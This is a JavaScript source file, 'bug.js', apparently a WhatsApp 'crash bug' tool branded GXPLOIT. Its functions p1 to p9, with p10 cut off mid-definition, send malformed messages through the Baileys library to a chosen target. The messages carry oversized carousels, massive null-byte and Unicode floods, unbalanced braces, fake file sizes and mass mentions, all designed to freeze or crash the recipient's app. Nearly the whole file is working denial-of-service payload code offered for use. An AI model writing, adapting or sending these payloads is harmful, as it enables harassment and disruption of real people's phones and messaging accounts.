// bug.js
const fs = require('fs');
const fsp = require('fs/promises');
const path = require('path');
const crypto = require('crypto');
const { createCipheriv, createHash, createHmac, hkdfSync, randomBytes, } = require('crypto');
const { generateWAMessageFromContent, generateWAMessage, generateMessageIDV2, proto } = require('@whiskeysockets/baileys');
const voipSettings = require('./voip_settings.json');

const sleep = (ms) => new Promise(resolve => setTimeout(resolve, ms));

// ========== PAYLOAD ASLI (p1 - p8) ==========

async function p1(sock, target) {
    let cards = [];
    let data = JSON.stringify({
        status: true,
        criador: "GXPLOIT",
        resultado: {
            type: "md",
            ws: {
                _events: { "CB:ib,,dirty": ["Array"] },
                _eventsCount: 800000,
                _maxListeners: 0,
                url: "wss://web.whatsapp.com/ws/chat",
                config: {
                    version: ["Array"],
                    browser: ["Array"],
                    waWebsocketUrl: "wss://web.whatsapp.com/ws/chat",
                    sockCectTimeoutMs: 20000,
                    keepAliveIntervalMs: 30000,
                    logger: {},
                    printQRInTerminal: false,
                    emitOwnEvents: true,
                    defaultQueryTimeoutMs: 60000,
                    customUploadHosts: [],
                    retryRequestDelayMs: 250,
                    maxMsgRetryCount: 5,
                    fireInitQueries: true,
                    auth: { Object: "authData" },
                    markOnlineOnsockCect: true,
                    syncFullHistory: true,
                    linkPreviewImageThumbnailWidth: 192,
                    transactionOpts: { Object: "transactionOptsData" },
                    generateHighQualityLinkPreview: false,
                    options: {},
                    appStateMacVerification: { Object: "appStateMacData" },
                    mobile: true,
                },
            },
        },
    });

    for (let r = 0; r < 1000; r++) {
        cards.push({
            body: { text: "" },
            header: {
                title: "",
                imageMessage: {
                    url: "https://mmg.whatsapp.net/o1/v/t24/f2/m269/AQN5SPRzLJC6O-BbxyC5MdKx4_dnGVbIx1YkCz7vUM_I4lZaqXevb8TxmFJPT0mbUhEuVm8GQzv0i1e6Lw4kX8hG-x21PraPl0Xb6bAVhA?ccb=9-4&oh=01_Q5Aa1wH8yrMTOlemKf-tfJL-qKzHP83DzTL4M0oOd0OA3gwMlg&oe=68723029&_nc_sid=e6ed6c&mms3=true",
                    mimetype: "image/jpeg",
                    fileSha256: "UFo9Q2lDI3u2ttTEIZUgR21/cKk2g1MRkh4w5Ctks7U=",
                    fileLength: "98",
                    height: 4,
                    width: 4,
                    mediaKey: "UBWMsBkh2YZ4V1m+yFzsXcojeEt3xf26Ml5SBjwaJVY=",
                    fileEncSha256: "9mEyFfxHmkZltimvnQqJK/62Jt3eTRAdY1GUPsvAnpE=",
                    directPath: "/o1/v/t24/f2/m269/AQN5SPRzLJC6O-BbxyC5MdKx4_dnGVbIx1YkCz7vUM_I4lZaqXevb8TxmFJPT0mbUhEuVm8GQzv0i1e6Lw4kX8hG-x21PraPl0Xb6bAVhA?ccb=9-4&oh=01_Q5Aa1wH8yrMTOlemKf-tfJL-qKzHP83DzTL4M0oOd0OA3gwMlg&oe=68723029&_nc_sid=e6ed6c",
                    mediaKeyTimestamp: "1749728782",
                },
                hasMediaAttachment: true,
            },
            nativeFlowMessage: { messageParamsJson: "", buttons: [{ name: "payment_info", buttonParamsJson: "{}" }] },
        });
    }

    let msg1 = await generateWAMessageFromContent(target, {
        viewOnceMessage: {
            message: {
                messageContextInfo: { deviceListMetadata: {}, deviceListMetadataVersion: 2 },
                interactiveMessage: {
                    body: { text: "" },
                    footer: { text: "\0" },
                    carouselMessage: { cards },
                    contextInfo: { participant: "0@s.whatsapp.net", quotedMessage: {}, remoteJid: "@s.whatsapp.net" },
                },
            },
        },
    }, {});
    await sock.relayMessage(target, msg1.message, { participant: { jid: target }, messageId: msg1.key.id });

    const comboPayload = JSON.stringify([JSON.parse(data), JSON.parse(data)]);
    let msg2 = await generateWAMessageFromContent(target, {
        viewOnceMessage: {
            message: {
                interactiveMessage: {
                    header: { title: "", hasMediaAttachment: false },
                    body: { text: "\u0000".repeat(77000) },
                    nativeFlowMessage: {
                        messageParamsJson: "{".repeat(5000),
                        buttons: [
                            { name: "single_select", buttonParamsJson: comboPayload + "\u0005".repeat(1000) },
                            { name: "wa_payment_transaction_details", buttonParamsJson: comboPayload + "\u0000".repeat(1000) },
                            { name: "wa_payment_learn_more", buttonParamsJson: comboPayload + "\u0000".repeat(1000) },
                            { name: "call_permission_request", buttonParamsJson: comboPayload + "\u0000".repeat(1000) },
                            { name: "galaxy_message", buttonParamsJson: comboPayload + "\u0000".repeat(1000) },
                        ],
                    },
                },
            },
        },
    }, {});
    await sock.relayMessage(target, msg2.message, { participant: { jid: target }, messageId: msg2.key.id });
}

async function p2(sock, target) {
    const interactiveContent = await generateWAMessageFromContent(target, {
        viewOnceMessage: {
            message: {
                interactiveMessage: {
                    body: { text: "\u0000" },
                    contextInfo: { participant: "0@s.whatsapp.net", remoteJid: "status@broadcast", mentionedJid: [target], isForwarded: true, forwardingScore: 999 },
                    nativeFlowMessage: { buttons: [{ name: "biz_trace", buttonParamsJson: JSON.stringify({ action: "galaxy_message" }) }] },
                    header: {},
                    footer: {},
                    cards: { title: "biz_trace", actions: [{ button: { text: "", id: "\u0000" } }] },
                },
            },
        },
    }, {});
    await sock.relayMessage(target, interactiveContent.message, {});

    let push = [];
    let buttt = [];
    for (let j = 0; j < 10; j++) {
        buttt.push({ name: "call_permission_request", buttonParamsJson: "\u0000".repeat(1000) });
    }
    for (let k = 0; k < 10500; k++) {
        push.push({
            body: { text: "\u0000\u0000\u0000\u0000\u0000".repeat(1000) },
            footer: { text: "" },
            header: {
                title: "\u0000\u0000\u0000\u0000",
                hasMediaAttachment: true,
                imageMessage: {
                    url: "https://mmg.whatsapp.net/v/t62.7118-24/19005640_1691404771686735_1492090815813476503_n.enc?ccb=11-4&oh=01_Q5AaIMFQxVaaQDcxcrKDZ6ZzixYXGeQkew5UaQkic-vApxqU&oe=66C10EEE&_nc_sid=5e03e0&mms3=true",
                    mimetype: "image/jpeg",
                    fileSha256: "dUyudXIGbZs+OZzlggB1HGvlkWgeIC56KyURc4QAmk4=",
                    fileLength: "1",
                    height: 0,
                    width: 0,
                    mediaKey: "LGQCMuahimyiDF58ZSB/F05IzMAta3IeLDuTnLMyqPg=",
                    fileEncSha256: "G3ImtFedTV1S19/esIj+T5F+PuKQ963NAiWDZEn++2s=",
                    directPath: "/v/t62.7118-24/19005640_1691404771686735_1492090815813476503_n.enc?ccb=11-4&oh=01_Q5AaIMFQxVaaQDcxcrKDZ6ZzixYXGeQkew5UaQkic-vApxqU&oe=66C10EEE&_nc_sid=5e03e0",
                    mediaKeyTimestamp: "1721344123",
                    jpegThumbnail: "/9j/4AAQSkZJRgABAQAAAQABAAD/2wCEABsbGxscGx4hIR4qLSgtKj04MzM4PV1CR0JHQl2NWGdYWGdYjX2Xe3N7l33gsJycsOD/2c7Z//////////////8BGxsbGxwbHiEhHiotKC0qPTgzMzg9XUJHQkdCXY1YZ1hYZ1iNfZd7c3uXfeCwnJyw4P/Zztn////////////////CABEIABkAGQMBIgACEQEDEQH/xAArAAADAQAAAAAAAAAAAAAAAAAAAQMCAQEBAQAAAAAAAAAAAAAAAAAAAgH/2gAMAwEAAhADEAAAAMSoouY0VTDIss//xAAeEAACAQQDAQAAAAAAAAAAAAAAARECEHFBUv/aAAgBAQABPwArUs0Reol+C4keR5tR1NH1b//EABQRAQAAAAAAAAAAAAAAAAAAACD/2gAIAQIBAT8AH//EABQRAQAAAAAAAAAAAAAAAAAAACD/2gAIAQMBAT8AH//Z",
                    scansSidecar: "igcFUbzFLVZfVCKxzoSxcDtyHA1ypHZWFFFXGe+0gV9WCo/RLfNKGw==",
                    scanLengths: [1024, 1024, 1024, 1024],
                    midQualityFileSha256: "qig0CvELqmPSCnZo7zjLP0LJ9+nWiwFgoQ4UkjqdQro=",
                },
            },
            nativeFlowMessage: { buttons: buttt },
        });
    }

    const carousel = await generateWAMessageFromContent(target, {
        viewOnceMessage: {
            message: {
                messageContextInfo: { deviceListMetadata: {}, deviceListMetadataVersion: 2 },
                interactiveMessage: {
                    body: { text: "\u0000\u0000\u0000\u0000".repeat(1000) },
                    footer: { text: "" },
                    header: { hasMediaAttachment: false },
                    carouselMessage: { cards: push },
                },
            },
        },
    }, {});
    await sock.relayMessage(target, carousel.message, { messageId: carousel.key.id });
}

async function p3(sock, target) {
    const Buldo = "@13135550002\n".repeat(22000);
    const Dozer = "_*~@15056662003~*_\n".repeat(22000);
    const XxX = "᬴᬴᬴".repeat(15000) + "꧔꧈".repeat(15000) + "ꦽ".repeat(20000);
    const Modap = "\u0000".repeat(1000000);
    const Hardware = "ꦽꦾ".repeat(82000);

    await sock.relayMessage(target, {
        viewOnceMessage: {
            message: {
                interactiveResponseMessage: {
                    body: { text: "" + "\n@5\n".repeat(100000), format: "DEFAULT" },
                    nativeFlowResponseMessage: {
                        buttons: [{
                            name: "call_permission_request",
                            buttonParamsJson: JSON.stringify({ buldo: Buldo, dozer: Dozer, spam: XxX, nulls: Modap, hardware: Hardware }),
                        }],
                    },
                },
            },
        },
    }, { participant: { jid: target } });
}

async function p4(sock, target) {
    for (let r = 0; r < 10; r++) {
        let msg = await generateWAMessageFromContent(target, {
            viewOnceMessage: {
                message: {
                    interactiveMessage: {
                        header: {
                            title: "GXPLOIT",
                            hasMediaAttachment: false,
                            locationMessage: {
                                degreesLatitude: 99999999,
                                degreesLongitude: -99999999,
                                name: "{".repeat(15000),
                                address: "{".repeat(15000),
                            },
                        },
                        contextInfo: { participant: "0@s.whatsapp.net", remoteJid: "X", mentionedJid: ["0@s.whatsapp.net"] },
                        body: { text: "GXPLOIT" + "_*~@2~*_\n".repeat(10100) + "ោ៝".repeat(10000) },
                        nativeFlowMessage: { messageParamsJson: "{".repeat(15000) },
                    },
                },
            },
        }, {});
        await sock.relayMessage(target, msg.message, { participant: { jid: target }, messageId: msg.key.id });
    }
}

async function p5(sock, target) {
    await sock.relayMessage(target, {
        viewOnceMessage: {
            message: {
                interactiveMessage: {
                    header: { hasMediaAttachment: false, title: "ោ".repeat(10000) },
                    body: { text: "GXPLOIT" + "ꦾ".repeat(15000) },
                    nativeFlowMessage: { messageParamsJson: "{".repeat(15000) },
                },
            },
        },
    }, {});
    await sock.relayMessage(target, {
        viewOnceMessage: {
            message: {
                buttonsMessage: {
                    text: "GXPLOIT",
                    contentText: "null",
                    buttons: [{
                        buttonId: "{".repeat(10000),
                        buttonText: { displayText: "\u0000".repeat(9999) },
                        type: "NATIVE_FLOW",
                        nativeFlowInfo: { name: "cta_url", paramsJson: "{".repeat(50000) },
                    }],
                    headerType: "TEXT",
                },
            },
        },
    }, {});
}

async function p6(sock, target) {
    const msg = {
        viewOnceMessage: {
            message: {
                interactiveMessage: {
                    header: { hasMediaAttachment: false, title: "OXX" },
                    body: { text: "GXPLOIT" },
                    nativeFlowMessage: {
                        newsletterAdminInviteMessage: {
                            newsletterJid: "120363420467511096@newsletter",
                            newsletterName: "GXPLOIT" + "ꦽ".repeat(10000),
                            caption: "Masuk" + "ꦾ".repeat(10000),
                            inviteExpiration: "9282682616283736",
                        },
                        buttons: [
                            { name: "single_select", buttonParamsJson: "\u0000".repeat(1000) },
                            { name: "call_permission_request", buttonParamsJson: "\u0000".repeat(1000) },
                            { name: "cta_url", buttonParamsJson: "\u0000".repeat(1000) },
                            { name: "cta_call", buttonParamsJson: "\u0000".repeat(1000) },
                            { name: "cta_copy", buttonParamsJson: "\u0000".repeat(1000) },
                            { name: "cta_reminder", buttonParamsJson: "\u0000".repeat(1000) },
                            { name: "cta_cancel_reminder", buttonParamsJson: "\u0000".repeat(1000) },
                            { name: "address_message", buttonParamsJson: "\u0000".repeat(1000) },
                            { name: "send_location", buttonParamsJson: "\u0000".repeat(1000) },
                            { name: "quick_reply", buttonParamsJson: "\u0000".repeat(1000) },
                            { name: "mpm", buttonParamsJson: "\u0000".repeat(1000) },
                            { name: "payment_info", buttonParamsJson: "\u0000".repeat(1000) },
                            { name: "payment_status", buttonParamsJson: "\u0000".repeat(1000) },
                            { name: "share_payment_status", buttonParamsJson: "\u0000".repeat(1000) },
                            { name: "galaxy_message", buttonParamsJson: "\u0000".repeat(1000) },
                        ],
                    },
                },
            },
        },
    };
    await sock.relayMessage(target, msg, {});
}

async function p7(sock, target) {
    for (let i = 0; i <= 10; i++) {
        const WebThumb = `https://${"ꦾ".repeat(100)}.com/`;
        const virtex = `조로𝙾𝚡𝚢𝚘𝚙𝚎𝚜🐉버그\n${"ꦾ".repeat(10000)}`;

        const VcardQuoted = {
            key: { fromMe: false, participant: `0@s.whatsapp.net`, remoteJid: "0@s.whatsapp.net" },
            message: {
                documentMessage: {
                    url: "https://mmg.whatsapp.net/v/t62.7119-24/30578306_700217212288855_4052360710634218370_n.enc?ccb=11-4&oh=01_Q5AaIOiF3XM9mua8OOS1yo77fFbI23Q8idCEzultKzKuLyZy&oe=66E74944&_nc_sid=5e03e0&mms3=true",
                    mimetype: "application/vnd.openxmlformats-officedocument.presentationml.slideshow",
                    fileSha256: "ld5gnmaib+1mBCWrcNmekjB4fHhyjAPOHJ+UMD3uy4k=",
                    fileLength: "974197419741",
                    pageCount: "974197419741",
                    mediaKey: "5c/W3BCWjPMFAUUxTSYtYPLWZGWuBV13mWOgQwNdFcg=",
                    fileName: "⏤͟͟͞͞𝙾𝚌𝚝𝚘𝚋𝚎𝚛 𝙲𝚛𝚊𝚜𝚑 𝙶𝚎𝚗3⿻",
                    fileEncSha256: "pznYBS1N6gr9RZ66Fx7L3AyLIU2RY5LHCKhxXerJnwQ=",
                    directPath: "/v/t62.7119-24/30578306_700217212288855_4052360710634218370_n.enc?ccb=11-4&oh=01_Q5AaIOiF3XM9mua8OOS1yo77fFbI23Q8idCEzultKzKuLyZy&oe=66E74944&_nc_sid=5e03e0",
                    mediaKeyTimestamp: "1715880173",
                    contactVcard: true,
                },
                title: "⏤͟͟͞͞𝙾𝚌𝚝𝚘𝚋𝚎𝚛 𝙲𝚛𝚊𝚜𝚑 𝙶𝚎𝚗3⿻" + "ꦾ".repeat(103000),
                body: { text: "⚔️=> ⏤͟͟͞͞𝙾𝚌𝚝𝚘𝚋𝚎𝚛 𝙲𝚛𝚊𝚜𝚑 𝙶𝚎𝚗3⿻" + "ꦾ".repeat(103000) + "@1".repeat(150000) },
                nativeFlowMessage: {},
                contextInfo: {
                    mentionedJid: ["1@newsletter"],
                    groupMentions: [{ groupJid: "1@newsletter", groupSubject: "⏤͟͟͞͞𝙾𝚌𝚝𝚘𝚋𝚎𝚛 𝙲𝚛𝚊𝚜𝚑 𝙶𝚎𝚗3⿻" }],
                },
            },
            contextInfo: {
                mentionedJid: [target],
                externalAdReply: {
                    showAdAttribution: true,
                    title: "⏤͟͟͞͞𝙾𝚌𝚝𝚘𝚋𝚎𝚛 𝙲𝚛𝚊𝚜𝚑 𝙶𝚎𝚗3⿻",
                    body: "⏤͟͟͞͞𝙾𝚌𝚝𝚘𝚋𝚎𝚛 𝙲𝚛𝚊𝚜𝚑 𝙶𝚎𝚗3⿻",
                    mediaType: 3,
                    renderLargerThumbnail: true,
                    thumbnailUrl: "your-thumbnail-url-here",
                    sourceUrl: "https://t.me/apex",
                },
                forwardedNewsletterMessageInfo: {
                    newsletterJid: "120363321780343299@newsletter",
                    serverMessageId: 1,
                    newsletterName: "⏤͟͟͞͞𝙾𝚌𝚝𝚘𝚋𝚎𝚛 𝙲𝚛𝚊𝚜𝚑 𝙶𝚎𝚗3⿻",
                },
            },
            expiryTimestamp: 0,
            amount: { value: "999999999", offset: 999999999, currencyCode: "CRASHCODE9741" },
            background: {
                id: "100",
                fileLength: "928283",
                width: 1000,
                height: 1000,
                mimetype: "application/vnd.ms-powerpoint",
                placeholderArgb: 4278190080,
                textArgb: 4294967295,
                subtextArgb: 4278190080,
            },
        };

        const combinedPayload = {
            viewOnceMessage: {
                message: {
                    imageMessage: {
                        url: "https://mmg.whatsapp.net/v/t62.7118-24/35284527_643231744938351_8591636017427659471_n.enc?ccb=11-4&oh=01_Q5AaIF8-zrQNGs5lAiDqXBhinREa4fTrmFipGIPYbWmUk9Fc&oe=67C9A6D5&_nc_sid=5e03e0&mms3=true",
                        mimetype: "image/jpeg",
                        caption: "조로𝙾𝚌𝚝𝚘𝚋𝚎𝚛 𝙲𝚛𝚊𝚜𝚑 𝙶𝚎𝚗3🐉버그" + "\u0000".repeat(199) + "ꦾ".repeat(1000),
                        fileSha256: "ud/dBUSlyour8dbMBjZxVIBQ/rmzmerwYmZ76LXj+oE=",
                        fileLength: "99999999999",
                        height: 307,
                        width: 734,
                        mediaKey: "TgT5doHIxd4oBcsaMlEfa+nPAw4XWmsQLV4PDH1jCPw=",
                        fileEncSha256: "IkoJOAPpWexlX2UnqVd5Qad4Eu7U5JyMZeVR1kErrzQ=",
                        directPath: "/v/t62.7118-24/35284527_643231744938351_8591636017427659471_n.enc?ccb=11-4&oh=01_Q5AaIF8-zrQNGs5lAiDqXBhinREa4fTrmFipGIPYbWmUk9Fc&oe=67C9A6D5&_nc_sid=5e03e0",
                        mediaKeyTimestamp: "1738686532",
                        jpegThumbnail: "/9j/4AAQSkZJRgABAQAAAQABAAD/2wCEABsbGxscGx4hIR4qLSgtKj04MzM4PV1CR0JHQl2NWGdYWGdYjX2Xe3N7l33gsJycsOD/2c7Z//////////////8BGxsbGxwbHiEhHiotKC0qPTgzMzg9XUJHQkdCXY1YZ1hYZ1iNfZd7c3uXfeCwnJyw4P/Zztn////////////////CABEIAB4ASAMBIgACEQEDEQH/xAArAAACAwEAAAAAAAAAAAAAAAAEBQACAwEBAQAAAAAAAAAAAAAAAAAAAAD/2gAMAwEAAhADEAAAABFJdjZe/Vg2UhejAE5NIYtFbEeJ1xoFTkCLj9KzWH//xAAoEAABAwMDAwMFAAAAAAAAAAABAAIDBBExITJBEBJRBRMUIiNicoH/2gAIAQEAAT8AozeOpd+K5UBBiIfsUoAd9OFBv/idkrtJaCrEFEnCpJxCXg4cFBHEXgv2kp9ENCMKujEZaAhfhDKqmt9uLs4CFuUSA09KcM+M178CRMnZKNHaBep7mqK1zfwhlRydp8hPbAQSLgoDpHrQP/ZRylmmtlVj7UbvI6go6oBf/8QAFBEBAAAAAAAAAAAAAAAAAAAAMP/aAAgBAgEBPwAv/8QAFBEBAAAAAAAAAAAAAAAAAAAAMP/aAAgBAwEBPwAv/9k=",
                        scansSidecar: "nxR06lKiMwlDForPb3f4fBJq865no+RNnDKlvffBQem0JBjPDpdtaw==",
                        scanLengths: [2226, 6362, 4102, 6420],
                        midQualityFileSha256: "erjot3g+S1YfsbYqct30GbjvXD2wgQmog8blam1fWnA=",
                        contextInfo: {
                            participant: "0@s.whatsapp.net",
                            mentionedJid: [target, "0@s.whatsapp.net"],
                            isForwarded: true,
                            forwardedNewsletterMessageInfo: {
                                newsletterJid: "120363409362506610@newsletter",
                                serverMessageId: 1,
                                newsletterName: `조로𝙾𝚌𝚝𝚘𝚋𝚎𝚛 𝙲𝚛𝚊𝚜𝚑 𝙶𝚎𝚗3🐉버그${"ꥈꥈꥈꥈꥈꥈ".repeat(10)}`,
                                contentType: 3,
                                accessibilityText: "kontol",
                            },
                        },
                    },
                },
            },
            groupMentionedMessage: {
                message: {
                    interactiveMessage: {
                        header: {
                            documentMessage: {
                                url: "https://mmg.whatsapp.net/v/t62.7119-24/40377567_1587482692048785_2833698759492825282_n.enc?ccb=11-4&oh=01_Q5AaIEOZFiVRPJrllJNvRA-D4JtOaEYtXl0gmSTFWkGxASLZ&oe=666DBE7C&_nc_sid=5e03e0&mms3=true",
                                mimetype: "application/vnd.openxmlformats-officedocument.wordprocessingml.document",
                                fileSha256: "ld5gnmaib+1mBCWrcNmekjB4fHhyjAPOHJ+UMD3uy4k=",
                                fileLength: "999999999999",
                                pageCount: 0x9ff9ff9ff1ff8ff4ff5f,
                                mediaKey: "5c/W3BCWjPMFAUUxTSYtYPLWZGWuBV13mWOgQwNdFcg=",
                                fileName: `妥𝙂𝙤𝙯𝙪𝙟𝙞𝘽𝙡𝙖𝙣𝙠𝙐𝙞楤.pdf`,
                                fileEncSha256: "pznYBS1N6gr9RZ66Fx7L3AyLIU2RY5LHCKhxXerJnwQ=",
                                directPath: "/v/t62.7119-24/40377567_1587482692048785_2833698759492825282_n.enc?ccb=11-4&oh=01_Q5AaIEOZFiVRPJrllJNvRA-D4JtOaEYtXl0gmSTFWkGxASLZ&oe=666DBE7C&_nc_sid=5e03e0",
                                mediaKeyTimestamp: "1715880173",
                            },
                            hasMediaAttachment: true,
                        },
                        body: { text: "妥 GXPLOIT 楤" + "ꦾ".repeat(150000) + "@1".repeat(250000) },
                        nativeFlowMessage: {},
                        contextInfo: {
                            mentionedJid: Array.from({ length: 5 }, () => "1@newsletter"),
                            groupMentions: [{ groupJid: "1@newsletter", groupSubject: "GXPLOIT" }],
                            isForwarded: true,
                            quotedMessage: {
                                documentMessage: {
                                    url: "https://mmg.whatsapp.net/v/t62.7119-24/23916836_520634057154756_7085001491915554233_n.enc?ccb=11-4&oh=01_Q5AaIC-Lp-dxAvSMzTrKM5ayF-t_146syNXClZWl3LMMaBvO&oe=66F0EDE2&_nc_sid=5e03e0",
                                    mimetype: "application/vnd.openxmlformats-officedocument.presentationml.presentation",
                                    fileSha256: "QYxh+KzzJ0ETCFifd1/x3q6d8jnBpfwTSZhazHRkqKo=",
                                    fileLength: "999999999999",
                                    pageCount: 0x9ff9ff9ff1ff8ff4ff5f,
                                    mediaKey: "lCSc0f3rQVHwMkB90Fbjsk1gvO+taO4DuF+kBUgjvRw=",
                                    fileName: "GXPLOIT",
                                    fileEncSha256: "wAzguXhFkO0y1XQQhFUI0FJhmT8q7EDwPggNb89u+e4=",
                                    directPath: "/v/t62.7119-24/23916836_520634057154756_7085001491915554233_n.enc?ccb=11-4&oh=01_Q5AaIC-Lp-dxAvSMzTrKM5ayF-t_146syNXClZWl3LMMaBvO&oe=66F0EDE2&_nc_sid=5e03e0",
                                    mediaKeyTimestamp: "1724474503",
                                    contactVcard: true,
                                    thumbnailDirectPath: "/v/t62.36145-24/13758177_1552850538971632_7230726434856150882_n.enc?ccb=11-4&oh=01_Q5AaIBZON6q7TQCUurtjMJBeCAHO6qa0r7rHVON2uSP6B-2l&oe=669E4877&_nc_sid=5e03e0",
                                    thumbnailSha256: "njX6H6/YF1rowHI+mwrJTuZsw0n4F/57NaWVcs85s6Y=",
                                    thumbnailEncSha256: "gBrSXxsWEaJtJw4fweauzivgNm2/zdnJ9u1hZTxLrhE=",
                                    jpegThumbnail: "",
                                },
                            },
                        },
                    },
                },
            },
            singleSelectMessage: {
                name: "single_select",
                params: {
                    title: "\u200C".repeat(9000),
                    sections: [{
                        title: "\u200C".repeat(9000),
                        rows: Array(50).fill().map(() => ({
                            title: "\u200D".repeat(9000),
                            description: "\u200D".repeat(9000),
                            rowId: "\u200D".repeat(9000),
                        })),
                    }],
                    contextInfo: {
                        mentionedJid: [target],
                        forwardingScore: 999,
                        isForwarded: true,
                        externalAdReply: {
                            title: "GXPLOIT",
                            body: "GXPLOIT" + "\u200E".repeat(90000),
                            mediaType: 2,
                            thumbnailUrl: "https://files.catbox.moe/ri8m1p.jpg",
                            sourceUrl: WebThumb,
                        },
                    },
                },
            },
            ephemeralMessage: {
                message: {
                    interactiveMessage: {
                        header: {
                            documentMessage: {
                                url: "https://mmg.whatsapp.net/v/t62.7119-24/30958033_897372232245492_2352579421025151158_n.enc?ccb=11-4&oh=01_Q5AaIOBsyvz-UZTgaU-GUXqIket-YkjY-1Sg28l04ACsLCll&oe=67156C73&_nc_sid=5e03e0&mms3=true",
                                mimetype: "application/vnd.openxmlformats-officedocument.presentationml.presentation",
                                fileSha256: "QYxh+KzzJ0ETCFifd1/x3q6d8jnBpfwTSZhazHRkqKo=",
                                fileLength: "109951162777600",
                                pageCount: 9999999999,
                                mediaKey: "45P/d5blzDp2homSAvn86AaCzacZvOBYKO8RDkx5Zec=",
                                fileName: "\u0003".repeat(100),
                                fileEncSha256: "LEodIdRH8WvgW6mHqzmPd+3zSR61fXJQMjf3zODnHVo=",
                                directPath: "/v/t62.7119-24/30958033_897372232245492_2352579421025151158_n.enc?ccb=11-4&oh=01_Q5AaIOBsyvz-UZTgaU-GUXqIket-YkjY-1Sg28l04ACsLCll&oe=67156C73&_nc_sid=5e03e0",
                                mediaKeyTimestamp: "1726867151",
                                contactVcard: true,
                                jpegThumbnail: "https://files.catbox.moe/m33kq5.jpg",
                            },
                            hasMediaAttachment: true,
                        },
                        body: { text: virtex },
                        nativeFlowMessage: { name: "call_permission_request", messageParamsJson: "\u0000".repeat(5000) },
                        contextInfo: {
                            mentionedJid: [target],
                            forwardingScore: 1,
                            isForwarded: true,
                            fromMe: false,
                            participant: "0@s.whatsapp.net",
                            remoteJid: "status@broadcast",
                            quotedMessage: {
                                documentMessage: {
                                    url: "https://mmg.whatsapp.net/v/t62.7119-24/23916836_520634057154756_7085001491915554233_n.enc?ccb=11-4&oh=01_Q5AaIC-Lp-dxAvSMzTrKM5ayF-t_146syNXClZWl3LMMaBvO&oe=66F0EDE2&_nc_sid=5e03e0",
                                    mimetype: "application/vnd.openxmlformats-officedocument.presentationml.presentation",
                                    fileSha256: "QYxh+KzzJ0ETCFifd1/x3q6d8jnBpfwTSZhazHRkqKo=",
                                    fileLength: "999999999999",
                                    pageCount: 9999999999999,
                                    mediaKey: "lCSc0f3rQVHwMkB90Fbjsk1gvO+taO4DuF+kBUgjvRw=",
                                    fileName: "Bokep 18+",
                                    fileEncSha256: "wAzguXhFkO0y1XQQhFUI0FJhmT8q7EDwPggNb89u+e4=",
                                    directPath: "/v/t62.7119-24/23916836_520634057154756_7085001491915554233_n.enc?ccb=11-4&oh=01_Q5AaIC-Lp-dxAvSMzTrKM5ayF-t_146syNXClZWl3LMMaBvO&oe=66F0EDE2&_nc_sid=5e03e0",
                                    mediaKeyTimestamp: "1724474503",
                                    contactVcard: true,
                                    thumbnailDirectPath: "/v/t62.36145-24/13758177_1552850538971632_7230726434856150882_n.enc?ccb=11-4&oh=01_Q5AaIBZON6q7TQCUurtjMJBeCAHO6qa0r7rHVON2uSP6B-2l&oe=669E4877&_nc_sid=5e03e0",
                                    thumbnailSha256: "njX6H6/YF1rowHI+mwrJTuZsw0n4F/57NaWVcs85s6Y=",
                                    thumbnailEncSha256: "gBrSXxsWEaJtJw4fweauzivgNm2/zdnJ9u1hZTxLrhE=",
                                    jpegThumbnail: "https://files.catbox.moe/m33kq5.jpg",
                                },
                            },
                        },
                    },
                },
            },
            vcardQuoted: VcardQuoted,
        };

        await sock.relayMessage(target, combinedPayload, {});
    }
}

async function p8(sock, target) {
    const virtex = `\n${"ꦾ".repeat(10000)}`;
    const PayloadDoc = "ោ៝".repeat(10000);
    // catbox jrs8gg.jpg sudah 404 → pakai foto lokal; hasil imageMessage-nya sama.
    const imageCrash = path.join(__dirname, "../../media/GXPLOIT/bkp.jpg");

    const album = await generateWAMessageFromContent(target, {
        albumMessage: {
            expectedImageCount: 999,
            expectedVideoCount: 666,
            contextInfo: {
                mentionedJid: [target],
                externalAdReply: { title: "GXPLOIT", body: "{".repeat(20000), mediaType: 1 },
            },
        },
    }, { userJid: target, upload: sock.waUploadToServer });
    await sock.relayMessage(target, album.message, { messageId: album.key.id });

    for (let i = 0; i < 100; i++) {
        const imgMsg = await generateWAMessage(target, { image: { url: imageCrash }, caption: "GXPLOITx.id" }, { upload: sock.waUploadToServer });
        await sock.relayMessage(target, imgMsg.message, { messageId: imgMsg.key.id });
    }

    const message = {
        viewOnceMessage: {
            message: {
                interactiveMessage: {
                    body: { text: "GXPLOIT", format: "DEFAULT" },
                    nativeFlowMessage: {
                        buttons: [
                            { name: "quick_reply", paramsJson: "\u0000".repeat(20000) },
                            { name: "single_select", paramsJson: "\u0000".repeat(20000) },
                            { name: "cta_copy", paramsJson: "\u0000".repeat(20000) },
                            { name: "cta_call", paramsJson: "\u0000".repeat(20000) },
                            { name: "review_and_pay", paramsJson: "\u0000".repeat(20000) },
                            { name: "payment_requested", paramsJson: "\u0000".repeat(20000) },
                            { name: "call_permission_request", paramsJson: "\u0000".repeat(20000) },
                            { name: "cta_reminder", paramsJson: "\u0000".repeat(20000) },
                            { name: "cta_cancel_reminder", paramsJson: "\u0000".repeat(20000) },
                            { name: "address_message", paramsJson: "\u0000".repeat(20000) },
                            { name: "send_location", paramsJson: "\u0000".repeat(20000) },
                            { name: "mpm", paramsJson: "\u0000".repeat(20000) },
                            { name: "channel_invite", paramsJson: JSON.stringify({ groupJid: "1203630xxxxxx@g.us", inviteCode: "AbCdEfGhIjKLMN", groupName: "Channel" + PayloadDoc, caption: "Crash" + virtex }) },
                            { name: "group_invite", paramsJson: JSON.stringify({ groupJid: "1203630yyyyyy@g.us", inviteCode: "XyZpQrStUvWxYz", groupName: "Group" + PayloadDoc, caption: "Crash" + virtex }) },
                        ],
                    },
                },
            },
        },
    };
    await sock.relayMessage(target, message, {});
}

async function p9(sock, target) {
    await sock.relayMessage(target, {
        groupStatusMessageV2: {
            message: {
                interactiveResponseMessage: {
                    body: {
                        text: "GXPLOIT",
                        format: "DEFAULT"
                    },
                    nativeFlowResponseMessage: {
                        name: "galaxy_message",
                        paramsJson: "",
                        version: 3
                    },
                    contextInfo: {
                        remoteJid: Math.random().toString(36) + "\u0000".repeat(20000), // 90000
                        isForwarded: true,
                        forwardingScore: 9999,
                        urlTrackingMap: {
                            urlTrackingMapElements: Array.from({ length: 109000 }, (_, n) => ({ // 209000
                                participant: `62${n + 720599}@s.whatsapp.net`
                            }))
                        },
                    },
                },
            },
        },
    }, { participant: { jid: target } });
}

async function p10(sock, target) {
    let message = {
        viewOnceMessage: {
            message: {
                messageContextInfo: {
                    deviceListMetadata: {},
                    deviceListMetadataVersion: 2,
                },
                interactiveMessage: {
                    contextInfo: {
                        mentionedJid: [target],
